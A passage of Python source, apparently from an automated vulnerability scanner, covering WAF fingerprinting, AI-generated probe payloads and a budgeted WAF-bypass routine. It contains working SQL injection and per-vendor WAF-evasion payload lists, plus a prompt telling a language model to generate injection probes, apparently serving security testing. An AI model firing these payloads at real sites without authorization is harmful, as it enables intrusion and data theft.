        status_bonus = 0.05 if normal_status != attack_status else 0.0
        total_diff = min(1.0, length_diff * 0.35 + content_diff * 0.6 + status_bonus)

        return total_diff > threshold, total_diff

    async def _get_normal_response(
        self,
        url: str,
        session,
        force_refresh: bool = False
    ) -> Tuple[int, str, Dict]:
        async with self._normal_resp_lock:
            now = time.time()
            if url in self._normal_resp_cache and not force_refresh:
                cached_resp, timestamp = self._normal_resp_cache[url]
                if now - timestamp < self.NORMAL_RESP_CACHE_TTL:
                    return cached_resp

        try:
            resp = await async_get(url, session=session, timeout=10, no_retry=True)
            if isinstance(resp, tuple) and len(resp) >= 2:
                status = resp[0]
                text = resp[1] if resp[1] else ""
                headers = resp[2] if len(resp) > 2 else {}
                if status in (200, 301, 302, 307):
                    fresh = (status, text, headers)
                    async with self._normal_resp_lock:
                        self._normal_resp_cache[url] = (fresh, time.time())
                    return fresh
        except Exception as e:  # noqa: BLE001
            logger.debug(f"刷新正常响应失败: {e}")

        return (200, "", {})

    async def _ai_mutate_payload(self, error_msg: str, original_payload: str, param_name: str = "", waf_type: str = None) -> List[str]:
        try:
            from vulnclaw.ai.dispatcher import PayloadGenerator
            if self._ai_generator is None:
                self._ai_generator = PayloadGenerator()
            result = await self._ai_generator.generate(
                error_msg=error_msg,
                context=original_payload,
                param_name=param_name,
                waf_type=waf_type
            )
            if result and isinstance(result, list):
                payloads = []
                for item in result:
                    if isinstance(item, dict) and "payload" in item:
                        payloads.append(item["payload"])
                    elif isinstance(item, str):
                        payloads.append(item)
                unique = list(dict.fromkeys([original_payload] + payloads))
                return unique[:3]
        except Exception as e:  # noqa: BLE001
            logger.debug(f"AI Payload 生成失败: {e}")
        return [original_payload]

    async def _probe_payloads(
        self,
        url: str,
        param: str,
        context_hint: str = "",
        max_count: int = None,
        base_payloads: List[Tuple[str, str]] = None,
    ) -> List[Tuple[str, str]]:
        """AI 探针前置 + 固定 payload 兜底（"AI 层2"接线，2026-09-16）。

        背景：``_ai_probe``（AI 生成 2-3 个针对性探针）早已实现，但**全项目无任何调用点**
        —— 属"已定义但悬空"的能力。此处提供统一接线点，让引擎用一行即可获得
        "AI 优先探针"而无需感知 AI 是否存在。

        设计（顺序即成本模型）：
          1. **AI 探针排在最前**：低误报、能触发明显差异回显 → 利于"早命中早停"，
             对多数参数只需 1-3 个请求就能定性；
          2. **固定 payload 列表完整追加在探针之后，不替代**。
             理由（保守原则）：AI 探针只能提高"优先命中"的概率，**无法证明漏洞不存在**。
             若用探针替代固定列表，一旦 AI 判断失误就直接变成漏报，而
             "探针已覆盖固定列表能力"这一假设**从未被度量**。
             要真正收窄固定列表，应由命中率统计驱动 —— 参考项目已有的
             ``growth_shadow_mode`` 范式（先影子统计、有数据后再翻转开关）。
          3. 开关关闭 / 无参数 / 任何异常 → 返回**纯固定列表**（fail-open 到原行为，
             绝不因 AI 故障而少发 payload）。

        调用方约定：把返回值当普通 payload 列表遍历即可。
        """
        base_payloads = (
            list(base_payloads)
            if base_payloads is not None
            else self.get_payloads(param, max_count)
        )
        if not param or not settings.ai_probe_enabled:
            return base_payloads
        try:
            probes = await self._ai_probe(self.name, url, param, context_hint)
        except Exception as exc:  # noqa: BLE001
            logger.debug(f"[AI探针] {self.name} 生成失败，降级固定列表: {exc}")
            return base_payloads
        if not probes:
            return base_payloads
        ordered: List[Tuple[str, str]] = []
        seen = set()
        for probe_payload, probe_desc in probes.items():
            if probe_payload and probe_payload not in seen:
                seen.add(probe_payload)
                ordered.append((probe_payload, f"[AI探针] {probe_desc}"))
        ai_count = len(ordered)
        for item in base_payloads:
            if item[0] not in seen:
                seen.add(item[0])
                ordered.append(item)
        logger.debug(
            f"[AI探针] {self.name}/{param}: AI 前置 {ai_count} 条，"
            f"固定列表 {len(base_payloads)} 条完整保留（共 {len(ordered)}）"
        )
        return ordered

    @abstractmethod
    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        pass

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        return []

    def get_payloads(self, param: str = None, max_count: int = None) -> List[Tuple[str, str]]:
        if max_count is None:
            max_count = self.max_payloads

        cache_key = f"{param or 'default'}_{max_count}"
        if cache_key in self._payload_cache:
            return self._payload_cache[cache_key]

        payloads = self.payloads.copy()

        if param and param.lower() in self.priority_params:
            result = payloads[:max_count]
        else:
            half = max(3, len(payloads) // 2)
            result = payloads[:half] if max_count is None else payloads[:min(half, max_count)]
            if param and self.priority_params:
                for item in payloads:
                    desc = item[-1]
                    if any(kw in str(desc).lower() for kw in self.priority_params):
                        if item not in result:
                            result.append(item)

        if len(self._payload_cache) >= self._cache_max_size:
            oldest_key = next(iter(self._payload_cache))
            del self._payload_cache[oldest_key]
        self._payload_cache[cache_key] = result
        return result

    def reorder_payloads_by_param(self, param: str, max_count: int = None) -> List[Tuple[str, str]]:
        payloads = self.get_payloads(param, max_count)
        if not param:
            return payloads

        param_lower = param.lower()
        matched = []
        unmatched = []
        for item in payloads:
            p = item[0]
            desc = item[-1]
            if param_lower in str(p).lower() or param_lower in str(desc).lower():
                matched.append(item)
            else:
                unmatched.append(item)
        return matched + unmatched

    def is_param_relevant(self, param: str) -> bool:
        return True

    def get_priority_score(self, param: str) -> int:
        param_lower = param.lower()
        for i, p in enumerate(self.priority_params):
            if p in param_lower:
                return len(self.priority_params) - i
        return 0

    def is_boolean_param(self, param_value: str) -> bool:
        if not param_value:
            return False
        return param_value.lower() in ['true', 'false', '0', '1', 'yes', 'no']

    async def detect_waf(self, resp_text: str, headers=None) -> Optional[str]:
        """检测响应是否来自 WAF（返回 WAF 名称或 None）。

        ⚠️ 2026-11-02 审计修正（关键）：新增可选 `headers` 参数。

        为什么必须加（审计发现的真实缺陷）：签名表里有一批条目**本身就是响应头名**
        （`cf-ray` / `x-amzn-RequestId` / `X-Akamai-Transformed` / `X-Iinfo` /
        `X-Sucuri-ID` / `X-Varnish` …）。旧实现只把 `resp_text`（正文）拿来做子串匹配
        ⇒ **这些头名永远匹配不到正文**（除非正文恰好把响应头打印出来）。
        实测后果：Sucuri / Imperva / Akamai 这批**只靠响应头**自报家门的 WAF
        全部漏检（2026-11-02 真实形态对照里 Sucuri 403 页就是典型）。

        另一个并存的死代码：`core/utils.py:4357 detect_waf(headers, body)` 签名是对的
        （确实吃 headers），但全仓**0 个调用点** —— 它是"声明了但没接线"的又一例。
        ⇒ 正确做法是**把 headers 接到真正在用的这个方法上**（而不是给死代码找调用点）。

        向后兼容：`headers` 可选；不传时行为与旧实现**逐字节一致**（只扫正文）。
        """
        if not resp_text or not isinstance(resp_text, str):
            if not headers:
                return None
            return self._detect_waf_sync("", headers=headers)

        # ============================================================
        # ============================================================
        if len(resp_text) >= 20_000:
            return await asyncio.to_thread(self._detect_waf_sync, resp_text, headers)
        return self._detect_waf_sync(resp_text, headers=headers)

    def _detect_waf_sync(self, resp_text: str, headers=None) -> Optional[str]:
        """同步 WAF 签名匹配（两阶段，头指纹优先于正文措辞）。

        ⚠️ 2026-11-02 审计修正（真实缺陷）：旧实现把 `headers` 和正文**拼成一个
        字符串**然后按 `waf_signatures` 的**字典遍历顺序**取第一个命中。后果：

          · `akamai` 的签名里有 `Access Denied`（泛化度极高的**正文措辞**），
            而它在字典里排在 `sucuri` 之前 ⇒ 只要目标返回一句 "Access Denied"，
            **哪怕响应头明确写着 `X-Sucuri-ID`（Sucuri 自报家门）**，
            也会被判成 akamai（实测：`{'X-Sucuri-ID': '999'}` +
            `Access Denied` 正文 ⇒ 返回 `akamai`，应为 `sucuri`）。
          · `f5_bigip` 的签名 `F5` 在 `imperva`/`sucuri` 之前，同理可能抢先命中
            （`F5` 只有两个字符，在任意正文里都可能作为子串出现 —— 这是最弱的签名之一）。

        ⇒ 修法：**分两阶段**，且头指纹优先级绝对高于正文措辞：

          阶段 1 · 只扫响应头（键+值）。头是**边缘设备自己注入**的，应用层几乎
                   不可能伪造出"看起来像某家 WAF"的整套头 ⇒ 这是**最强证据**。
          阶段 2 · 只扫正文。正文措辞可被任意页面抄写 ⇒ **弱证据**，
                   只在没有任何头指纹时才用它下结论。

        这样 `X-Sucuri-ID` + "Access Denied" 会正确判成 `sucuri`（阶段 1 先命中），
        而纯正文 "Access Denied"（无任何头）仍判 `akamai`（阶段 2，保持旧行为）。

        为什么不干脆删掉弱签名（`F5` / `Access Denied`）：它们在真实的老式 WAF
        上确实出现过，删掉会造成漏检。**降级到阶段 2 而非删除**才是正确处置。
        """
        waf_signatures = {
            "cloudflare": ["cf-ray", "__cfduid", "cf_clearance", "Cloudflare", "Cloudflare Ray ID"],
            "aws_waf": ["x-amzn-RequestId", "AWS WAF", "Request blocked"],
            "modsecurity": ["ModSecurity", "www.modsecurity.org", "mod_security"],
            "akamai": ["X-Akamai-Transformed", "Akamai", "Access Denied"],
            "f5_bigip": ["X-Cnection", "X-F5-Client-IP", "BigIP", "F5"],
            "imperva": ["X-Iinfo", "Imperva", "Incapsula"],
            "sucuri": ["X-Sucuri-ID", "Sucuri"],
            "wordfence": ["Wordfence", "Generated by Wordfence"],
            "barracuda": ["X-Barracuda", "Barracuda"],
            "fortinet": ["X-Fortinet", "Fortinet"],
            "paloalto": ["X-Pan", "Palo Alto"],
            "radware": ["X-Radware", "Radware"],
            "citrix": ["X-Citrix", "Citrix"],
            "ddos_guard": ["X-DDOS-Guard", "DDOS-Guard"],
            "stackpath": ["X-StackPath", "StackPath"],
            "fastly": ["X-Served-By", "X-Cache", "Fastly"],
            "azure_waf": ["X-Msedge-Ref", "Azure", "Azure WAF"],
            "gcp_waf": ["X-GCP", "Google Cloud"],
            "aliyun_waf": ["X-Aliyun", "Aliyun", "Aliyun WAF"],
            "tencent_waf": ["X-Tencent", "Tencent"],
            "aws_cloudfront": ["X-Amz-Cf-Id", "CloudFront"],
        }

        # ============================================================
        # ============================================================
        if headers:
            try:
                _hdr_text = str(dict(headers)).lower()
            except Exception:  # noqa: BLE001 - Header object exceptions should not affect WAF detection
                _hdr_text = ""
                audit_suppressed()
            if _hdr_text:
                for waf_name, signatures in waf_signatures.items():
                    for sig in signatures:
                        if sig.lower() in _hdr_text:
                            return waf_name

        # ============================================================
        # Retain the old behavior when stage 1 misses to avoid missing old-style WAFs.
        # ============================================================
        resp_lower = str(resp_text or "").lower()
        for waf_name, signatures in waf_signatures.items():
            for sig in signatures:
                if _body_signature_hits(resp_lower, sig):
                    return waf_name
        return None

    async def _ai_probe(
        self,
        engine: str,
        url: str,
        param: str,
        context_hint: str = "",
    ) -> Dict[str, str]:
        """P6-3/AI 层2：AI 探针决策——为当前参数生成 2-3 个针对性探针 payload。

        由子引擎 check() 在固定 payload 列表前可选调用（发送前短路：payload 为空则
        跳过该组、避免无意义打点）。任何失败返回空表，调用方降级回原固定 payload。

        注意：本方法只生成 payload 文本，并不负责发送——发送仍由引擎原有链路完成，
        AI 仅做「该测什么」的决策（探针清单），规避固定列表的盲区。
        """
        if not settings.ai_probe_enabled:
            return {}
        from typing import Dict as _Dict
        engine_desc = getattr(self, "description", "") or ""
        if not param:
            return {}
        try:
            from vulnclaw.ai.core import get_llm_client
            client = get_llm_client()
        except Exception:  # noqa: BLE001
            return {}
        # T12: Narrow down to the registry (probe.generate), preserve word by word, only change references; fallback to embedded text on failure.
        from vulnclaw.ai.prompt_registry import render_or_fallback as _rof

        prompt = _rof(
            "probe.generate",
            "你是渗透测试专家。为以下场景生成 3 个简洁的漏洞探针 payload（JSON 数组）。\n"
            "\n"
            "引擎: {engine} - {engine_desc}\n"
            "目标URL: {url}\n"
            "参数名: {param}\n"
            "上下文提示: {context_hint}\n"
            "\n"
            "要求：\n"
            "- 探针只用于判断\"该参数是否可能存在该类型漏洞\"，不是完整 exploit\n"
            "- 优先无破坏性、低误报、能触发明显差异回显的探针\n"
            "- 单条 payload 不含换行，不做 URL 编码（调用方统一编码）\n"
            "- 只输出JSON数组: [[\"payload1\", \"用途\"], [\"payload2\", \"用途\"], [\"payload3\", \"用途\"]]\n"
            "- 若该参数与引擎类型明显无关，输出 []",
            engine=engine,
            engine_desc=engine_desc[:80],
            url=url[:200],
            param=param,
            context_hint=context_hint or '未知',
        )
        try:
            result = await asyncio.wait_for(
                client.ask(
                    prompt,
                    system="只输出JSON数组，不要任何其他文字。",
                    temperature=0.2, max_tokens=400, task_type="probe",
                    force_json=True,
                ),
                timeout=6.0,
            )
            import json as _json
            text = result if isinstance(result, str) else str(result)
            data = _json.loads(text.strip().lstrip("```json").rstrip("```").strip())
            probes: _Dict[str, str] = {}
            if isinstance(data, list):
                for item in data[:3]:
                    if isinstance(item, list) and len(item) >= 1:
                        probes[str(item[0])] = str(item[1]) if len(item) >= 2 else "AI探针"
                    elif isinstance(item, str):
                        probes[item] = "AI探针"
            return probes
        except Exception:  # noqa: BLE001
            return {}

    def get_waf_bypass_payloads(self, waf_type: str) -> List[str]:
        if waf_type in self._waf_bypass_cache:
            return self._waf_bypass_cache[waf_type]

        bypass_map = {
            "cloudflare": [
                "1' OR '1'='1'/*", "1' OR '1'='1'#", "1' OR '1'='1'-- -",
                "1'/**/OR/**/'1'='1", "1'%20OR%20'1'='1",
            ],
            "aws_waf": [
                "1' OR '1'='1'/**/", "1' OR 1=1/**/",
                "1' UNION/**/SELECT NULL-- -", "1'%0AOR%0A'1'='1",
            ],
            "modsecurity": [
                "1' OR '1'='1'%00", "1' OR 1=1%00",
                "1' UNION SELECT NULL%00", "1'/**/OR/**/'1'='1",
            ],
            "akamai": [
                "1' OR '1'='1'/*!*/", "1' OR 1=1/*!*/",
                "1' UNION SELECT NULL/*!*/", "1'%09OR%09'1'='1",
            ],
            "f5_bigip": [
                "1' OR '1'='1'--", "1' OR 1=1--",
                "1' UNION SELECT NULL--", "1'%23OR%23'1'='1",
            ],
            "aliyun_waf": [
                "1' OR '1'='1'/**/", "1' OR '1'='1' and 1=1",
                "1' UNION SELECT NULL,version()--",
            ],
            "tencent_waf": [
                "1' OR '1'='1'/*", "1' OR '1'='1'-- -",
                "1' AND 1=1 AND '1'='1",
            ],
        }

        payloads = bypass_map.get(waf_type, bypass_map.get("modsecurity", []))
        self._waf_bypass_cache[waf_type] = payloads
        return payloads

    @staticmethod
    def _sentinel_trim(url: str, items: list, cap_degraded: int):
        """Round5：WAF 哨兵联动——host 已 degraded ⇒ 收敛本函数试探请求量。

        硬拦截目标上 bypass 链每条 payload 都换来一发拦截响应，预算换不来信息；
        哨兵降级态下把试探列表砍到 cap_degraded 条（恢复态/ok 态不裁）。
        返回 (items, degraded: bool)。
        """
        try:
            from urllib.parse import urlparse as _up
            _h = (_up(str(url or '')).hostname or '').lower()
            from vulnclaw.core.waf_sentinel import host_status
            st = host_status(_h)
            if st.get('state') == 'degraded':
                logger.info(f"🛡️ [WAF哨兵] host {_h} 降级态：绕过链收敛到 {cap_degraded} 条")
                return items[:cap_degraded], True
        except Exception:  # noqa: BLE001
            pass
        return items, False
    async def try_waf_bypass(
        self,
        url: str,
        param: str,
        original_payload: str,
        parsed_query: str,
        session,
        waf_type: str,
        normal_resp: Tuple[int, str, Dict]
    ) -> Optional[Dict]:
        """P1-15b：同参数只真正尝试一次绕过（失败结果按 TTL 记忆）。

        引擎在 payload 循环里逐条调用本方法；若每次都跑完整绕过链，
        "一律 403"的硬拦截目标会把请求量放大一个数量级（实测单参数 135+ 请求）。
        这里对 (url, param) 记忆失败结果：重复调用零请求直接返回 None。
        """
        failed = getattr(self, "_waf_bypass_failed", None)
        if failed is None:
            failed = self._waf_bypass_failed = {}
        _key = (url, param)
        _ts = failed.get(_key)
        if _ts is not None and (time.time() - _ts) < _WAF_BYPASS_FAILED_TTL:
            logger.debug(f"[WAF] {param} 绕过已在 {(time.time()-_ts):.0f}s 前失败，跳过重复尝试")
            return None

        result = await self._try_waf_bypass_inner(
            url, param, original_payload, parsed_query, session, waf_type, normal_resp)
        if result is None:
            failed[_key] = time.time()
            if len(failed) > 512:
                for _k in list(failed)[:256]:
                    failed.pop(_k, None)
        return result

    async def _try_waf_bypass_inner(
        self,
        url: str,
        param: str,
        original_payload: str,
        parsed_query: str,
        session,
        waf_type: str,
        normal_resp: Tuple[int, str, Dict]
    ) -> Optional[Dict]:
        if not settings.enable_waf_bypass:
            return None

        from vulnclaw.core.scanner import safe_request
        from vulnclaw.engines.auxiliary_engines import WAFBypass

        if self._waf_bypass_tool is None:
            self._waf_bypass_tool = WAFBypass()

        # P1-15b: WAF bypass must be bounded (request count + wall clock).
        budget_left = int(settings.waf_bypass_max_requests or 8)
        deadline = time.monotonic() + float(
            settings.waf_bypass_max_seconds or 15)
        self._waf_bypass_budget = {"left": budget_left, "deadline": deadline}
        # 2026-11-16: dedicated mutation-stage pool (Q4: static stages starved the local mutation loop).
        _mut_left = int(settings.mutation_stage_budget_requests or 0)  # 显式属性（getattr 兜底守卫）
        _mut_deadline = time.monotonic() + float(settings.mutation_stage_budget_window_s or 30.0)  # 显式属性（getattr 兜底守卫）
        self._mutation_stage_budget = {"left": _mut_left, "deadline": _mut_deadline} if _mut_left > 0 else None

        def _exhausted() -> bool:
            b = self._waf_bypass_budget
            mut = self._mutation_stage_budget
            return (b["left"] <= 0 or time.monotonic() >= b["deadline"]) or (
                mut is not None and (mut["left"] <= 0 or time.monotonic() >= mut["deadline"])
            )

        def _spend() -> None:
            self._waf_bypass_budget["left"] -= 1

        def _mutation_exhausted() -> bool:
            # 2026-11-16: mutation stage honors BOTH pools (shared pool stays authoritative).
            mut = self._mutation_stage_budget
            if mut is not None and (mut["left"] <= 0 or time.monotonic() >= mut["deadline"]):
                return True
            return _exhausted()

        def _mutation_spend() -> None:
            # 2026-11-16: charge shared pool (static-stage accounting intact) plus the dedicated pool.
            _spend()
            mut = self._mutation_stage_budget
            if mut is not None:
                mut["left"] -= 1

        classic_payloads = [
            "' OR '1'='1--",
            "' OR '1'='1#",
            "admin'--",
            "admin'#",
            "1' OR '1'='1",
            "1' OR '1'='1#",
            "1' OR '1'='1--",
            "1' OR '1'='1#",
            "1' OR '1'='1--",
            "1' OR '1'='1#",
        ]
        
        # Round5：哨兵降级 ⇒ classic 探测列表收敛（每条都是一发拦截请求）
        classic_payloads, _deg1 = self._sentinel_trim(url, classic_payloads, 3)
        waf_blocked = False
        _no_resp = 0
        for classic_payload in classic_payloads:
            if _exhausted():
                logger.info("🧠 WAF 绕过终止：预算耗尽（第一阶段未完成）")
                return None
            try:
                _spend()
                test_url = build_attack_url(url, param, classic_payload, parsed_query)
                resp = await safe_request(test_url, session, method="GET", timeout=30, no_retry=True)
                if resp is None:
                    # P1-15b: If response is not received (throttled/banned/connection failed) → Cannot determine if WAF is bypassed
                    _no_resp += 1
                    if _no_resp >= 2:
                        logger.debug("WAF 绕过放弃：目标无响应（限流/封禁），跳过绕过")
                        return None
                    continue
                
                attack_status, attack_text = resp[0], resp[1]
                
                if attack_status == 403 or (attack_status == 200 and await self._is_waf_block_page(attack_text)):
                    waf_blocked = True
                    break
            except Exception:  # noqa: BLE001
                continue
        
        if not waf_blocked:
            logger.info(f"⚠️ WAF {waf_type} 未拦截经典签名，跳过绕过测试")
            return None

        logger.info(f"🧠 专项 WAF 绕过启动: {waf_type}")

        bypass_payloads = self._waf_bypass_tool.get_all_bypasses(original_payload, waf_type)
        bypass_payloads = [p for p in bypass_payloads if p != original_payload][:10]
        bypass_payloads.extend(self.get_waf_bypass_payloads(waf_type))

        # Round5：哨兵降级 ⇒ bypass 链收敛（15 条 → 5 条）
        bypass_payloads, _deg2 = self._sentinel_trim(url, bypass_payloads, 5)

        timeout = settings.timeout

        for bypass_payload in bypass_payloads[:15]:
            if _exhausted():
                logger.info("🧠 WAF 绕过终止：预算耗尽（静态绕过阶段）")
                return None
            try:
                _spend()
                test_url = build_attack_url(url, param, bypass_payload, parsed_query)
                resp = await safe_request(test_url, session, method="GET", timeout=timeout, no_retry=True)
                if resp is None:
                    continue

                attack_status, attack_text = resp[0], resp[1]

                if not isinstance(attack_text, str):
                    continue

                waf_detected = await self.detect_waf(attack_text)
                if waf_detected is not None:
                    continue

                # Third stage: Verify if the bypass is successful (reflected token/error/A-B test)
                success = await self._verify_waf_bypass_success(
                    url, param, bypass_payload, parsed_query, session, normal_resp
                )
                
                if success:
                    logger.info(f"✅ WAF 绕过成功: {waf_type} -> {bypass_payload[:30]}...")
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': bypass_payload,
                        'type': f'{self.name.upper()}-WAF绕过({waf_type})',
                        'engine_confidence': '高（WAF绕过）',
                        'confidence': 'high',
                        'evidence': f'WAF ({waf_type}) 被绕过',
                        'waf_bypass': True
                    }
            except Exception as e:  # noqa: BLE001
                logger.debug(f"WAF 绕过测试失败: {e}")

        logger.info("🧠 静态绕过未命中，启动本地规则自适应变异...")
        try:
            from vulnclaw.core.payload_mutator import PayloadMutator
            mutator = PayloadMutator()
            seen_local = set(bypass_payloads)
            local_variants: List[str] = []
            param_meta = None
            try:
                from vulnclaw.core.param_semantics import ParamMeta
                param_meta = None  # infer_param_meta absent in this tree; semantic ops degrade to full dict
            except Exception:  # noqa: BLE001 - semantic layer must never break the mutation ladder
                param_meta = None
            ops = mutator.operators_for(param_meta)
            block_fp = await self._is_waf_block_page(normal_resp[1] or "")
            for local_attempt in range(3):
                if block_fp:
                    variants_batch = mutator.mutate_waf_adaptive(original_payload, waf_detected=True, attempt=local_attempt, operators=ops)
                else:
                    variants_batch = mutator.mutate_combine(original_payload, level=min(5, 1 + local_attempt), operators=ops)
                for lp in variants_batch:
                    if lp != original_payload and lp not in seen_local:
                        seen_local.add(lp)
                        local_variants.append(lp)
                if len(local_variants) >= 12:
                    break
            logger.info(f"🧠 本地规则变异生成 {len(local_variants)} 个变体 (block_fp={block_fp})")

            for local_payload in local_variants:
                if _mutation_exhausted():
                    logger.info("🧠 WAF 绕过终止：预算耗尽（本地变异阶段）")
                    return None
                try:
                    _mutation_spend()
                    test_url = build_attack_url(url, param, local_payload, parsed_query)
                    resp = await safe_request(test_url, session, method="GET", timeout=timeout, no_retry=True)
                    if resp is None:
                        continue

                    attack_status, attack_text = resp[0], resp[1]

                    if not isinstance(attack_text, str):
                        continue

                    waf_detected = await self.detect_waf(attack_text)
                    if waf_detected is not None:
                        continue

                    success = await self._verify_waf_bypass_success(
                        url, param, local_payload, parsed_query, session, normal_resp
                    )

                    if success:
                        logger.info(f"✅ 本地规则变异绕过 WAF: {waf_type} -> {local_payload[:30]}...")
                        return {
                            'url': url,
                            'parameter': param,
                            'payload': local_payload,
                            'type': f'{self.name.upper()}-WAF绕过({waf_type})',
                            'engine_confidence': '中（本地规则变异）',
                            'confidence': 'medium',
                            'evidence': f'WAF ({waf_type}) 被本地规则变异绕过',
                            'waf_bypass': True,
                            'local_mutated': True,
                        }
                except Exception as e:  # noqa: BLE001
                    logger.debug(f"本地变异测试失败: {e}")
        except Exception as exc:  # noqa: BLE001
            logger.debug(f"本地规则变异不可用: {exc}")

        if _exhausted():
            logger.info("🧠 WAF 绕过终止：预算耗尽，跳过 AI 动态生成")
            return None

        logger.info("🧠 本地规则变异未绕过，尝试 AI 动态生成...")
        error_msg = f"WAF {waf_type} 拦截了 Payload: {original_payload}"
        # P1-15b: AI segment must be time-limited — Do not hang the entire scan if there is no network or model is unreachable
        _ai_timeout = max(1.0, min(5.0, deadline - time.monotonic()))
        try:
            ai_payloads = await asyncio.wait_for(
                self._ai_mutate_payload(error_msg, original_payload, param, waf_type),
                timeout=_ai_timeout,
            )
        except (asyncio.TimeoutError, asyncio.CancelledError):
            logger.info(f"🧠 AI 绕过生成超时（{_ai_timeout:.0f}s），放弃本轮绕过")
            return None
        except Exception as exc:  # noqa: BLE001
            logger.debug(f"AI 绕过生成失败: {exc}")
            return None

        for ai_payload in ai_payloads or []:
            if ai_payload == original_payload:
                continue
            if _exhausted():
                logger.info("🧠 WAF 绕过终止：预算耗尽（AI payload 验证阶段）")
                return None
            try:
                _spend()
                test_url = build_attack_url(url, param, ai_payload, parsed_query)
                resp = await safe_request(test_url, session, method="GET", timeout=timeout, no_retry=True)
                if resp is None:
                    continue

                attack_status, attack_text = resp[0], resp[1]

                if not isinstance(attack_text, str):
                    continue

                waf_detected = await self.detect_waf(attack_text)
                if waf_detected is not None:
                    continue

                success = await self._verify_waf_bypass_success(
                    url, param, ai_payload, parsed_query, session, normal_resp
                )
                
                if success:
                    logger.info(f"✅ AI 生成的 Payload 绕过 WAF: {ai_payload[:30]}...")
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': ai_payload,
                        'type': f'{self.name.upper()}-AI WAF绕过({waf_type})',
                        'engine_confidence': '高（AI动态绕过）',
                        'confidence': 'high',
                        'evidence': f'WAF ({waf_type}) 被 AI 生成 Payload 绕过',
                        'waf_bypass': True,
                        'ai_generated': True
                    }
            except Exception as e:  # noqa: BLE001
                logger.debug(f"AI Payload 测试失败: {e}")

        return None


    def _waf_bypass_take(self) -> bool:
        """消耗一次 WAF 绕过预算（含子步骤 _verify_waf_bypass_success）。

        仅在 `try_waf_bypass` 执行期间有效（预算对象存在）；否则恒返回 True
        （不影响其它调用方）。预算耗尽或超墙钟 → False，调用方应停止发请求。
        """
        budget = getattr(self, "_waf_bypass_budget", None)
        if not budget:
            return True
        if budget.get("left", 0) <= 0 or time.monotonic() >= budget.get("deadline", 0):
            return False
        budget["left"] -= 1
        return True

    def _note_waf_block(self, url: str, param: str) -> int:
        """记录一次 WAF 阻断（403/406），返回该参数累计被拦次数。

        P1-15b：配合 `try_waf_bypass` 的一次性记忆——绕过失败且连续被拦，
        说明后续 payload 大概率同样被拦，继续全量检测只是放大请求量。
        """
        counter = getattr(self, "_waf_blocked_count", None)
        if counter is None:
            counter = self._waf_blocked_count = {}
        key = (url, param)
        counter[key] = counter.get(key, 0) + 1
        return counter[key]

    def _note_unstable_block(self, url: str, param: str) -> int:
        """记录一次「目标不稳定」（0/429/5xx 且无 SQL 报错特征），返回该参数累计次数。

        2026-11-08：原先与 WAF 阻断共用 `_waf_blocked_count` 计数器 ⇒ 两条语义
        不同的轴互相干扰（一次 500 + 一次 403 就凑够 `_WAF_BLOCK_BAIL`，WAF 只拦了
        一族也被当成"持续阻断"）。拆成独立计数轴：WAF 阻断（按族）与目标不稳定
        （按参数）互不影响。
        """
        counter = getattr(self, "_unstable_blocked_count", None)
        if counter is None:
            counter = self._unstable_blocked_count = {}
        key = (url, param)
        counter[key] = counter.get(key, 0) + 1
        return counter[key]

    async def _is_waf_block_page(self, response_text: str) -> bool:
        """检测响应是否为WAF拦截页面"""
        waf_patterns = [
            r"access denied",
            r"forbidden",
            r"blocked",
            r"security",
            r"firewall",
            r"protection",
            r"challenge",
            r"captcha",
            r"error",
            r"unauthorized",
            r"invalid request",
        ]
        
        for pattern in waf_patterns:
            if re.search(pattern, response_text, re.IGNORECASE):
                return True
        return False

    async def _verify_waf_bypass_success(
        self,
        url: str,
        param: str,
        payload: str,
        parsed_query: str,
        session,
        normal_resp: Tuple[int, str, Dict]
    ) -> bool:
        """验证WAF绕过是否成功（⑥统一反射门槛：12位token反射/报错/A-B测试）

        三段式要求的最后一步：
        1. 生成唯一12位token，拼接进绕过payload
        2. 剥离基线后确认token在响应中新出现（反射）
        3. 或出现SQL报错签名，或A/B延时稳定可复现
        """
        # P1-15b: This method is a sub-step of try_waf_bypass, must share the same budget,
        # Otherwise, "each bypass payload × 4 verification requests" will increase the total request volume by 4 times.
        if not self._waf_bypass_take():
            return False

        reflected, _evidence = await self.reflective_validator.validate_reflection(
            url, param, payload, parsed_query, session,
            baseline_resp=normal_resp
        )
        if reflected:
            return True

        # 843/861/867 throw NameError caught by except Exception → Error signature/delayed second confirmation silent failure.
        from vulnclaw.core.scanner import safe_request
        try:
            # Second confirmation of error signature (missing reflection but database error = injection still successful)
            if not self._waf_bypass_take():
                return False
            test_payload = f"{payload} AND 1=2 AND '1'='"
            test_url = build_attack_url(url, param, test_payload, parsed_query)
            resp = await safe_request(test_url, session, method="GET", timeout=30)
            if resp is None:
                return False
            attack_text = resp[1] if resp[1] else ""

            error_patterns = [
                r"sql syntax",
                r"mysql|mariadb|postgresql|oracle|sqlite|mssql",
                r"syntax error|unclosed quotation|unterminated",
                r"database error|db error",
                r"exception|fatal|critical",
            ]
            for pattern in error_patterns:
                if re.search(pattern, attack_text, re.IGNORECASE):
                    return True

            if not self._waf_bypass_take():
                return False
            start_time = time.time()
            resp = await safe_request(test_url, session, method="GET", timeout=30)
            if resp is None:
                return False
            elapsed_1 = time.time() - start_time

            if not self._waf_bypass_take():
                return False
            start_time = time.time()
            resp = await safe_request(test_url, session, method="GET", timeout=30)
            if resp is None:
                return False
            elapsed_2 = time.time() - start_time

            if elapsed_1 > 3.0 and elapsed_2 > 3.0:
                # Not related to whether the WAF is bypassed. Log forgery and Log4j time difference in two historical false confirmations are
                # ⇒ Do not judge as "stable and reproducible delay", return False (conclusion returned to reflection/error lines);
                # · The control leg is significantly faster than the attack leg ⇒ The delay difference is truly caused by injection, return True with original meaning.
                _ctrl_url = build_attack_url(url, param, "1", parsed_query) if param else url
                _ctrl: List[float] = []
                for _ci in range(2):
                    if not self._waf_bypass_take():
                        break
                    _ct0 = time.time()
                    _ctrl_resp = await safe_request(_ctrl_url, session, method="GET", timeout=30)
                    if _ctrl_resp is None:
                        continue
                    _ctrl.append(time.time() - _ct0)
                if len(_ctrl) < 2:
                    return False
                _ctrl_sorted = sorted(_ctrl)
                _ctrl_median = (_ctrl_sorted[0] + _ctrl_sorted[1]) / 2.0
                _ctrl_spread = _ctrl_sorted[-1] - _ctrl_sorted[0]
                if _ctrl_median > 3.0 or _ctrl_spread >= 1.5:
                    logger.debug(
